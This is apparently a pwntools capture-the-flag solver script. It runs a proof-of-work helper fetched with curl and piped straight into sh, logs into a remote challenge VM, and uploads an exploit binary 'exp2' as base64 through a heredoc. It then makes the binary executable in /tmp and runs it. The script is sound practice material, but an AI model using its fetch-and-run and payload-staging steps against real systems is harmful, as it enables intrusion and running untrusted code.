#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("exp2", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

log.info("Waiting for boot...")
io.recvuntil(b"login: ", timeout=180)
log.info("Got login")

io.sendline(b"ctf")
sleep(2)
io.recvuntil(b"$ ", timeout=30)
log.info("Shell ready")

io.sendline(b"cd /tmp")
io.recvuntil(b"$ ", timeout=10)

log.info("Transferring...")
io.sendline(b"cat > /tmp/e.b64 << 'ENDDATA'")
sleep(0.2)

for i in range(0, len(encoded), 60):
    io.sendline(encoded[i:i+60].encode())
    sleep(0.01)

io.sendline(b"ENDDATA")
io.recvuntil(b"$ ", timeout=60)

io.sendline(b"base64 -d /tmp/e.b64 | gunzip > /tmp/e && chmod +x /tmp/e")
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"ls -la /tmp/e")
result = io.recvuntil(b"$ ", timeout=10)
log.info(f"File: {result.decode(errors='ignore').strip()}")

log.info("Running exploit...")
io.sendline(b"/tmp/e 2>&1")

try:
    while True:
        line = io.recvline(timeout=60)
        print(line.decode(errors='ignore'), end='')
        if b"$ " in line:
            break
except:
    pass

io.close()
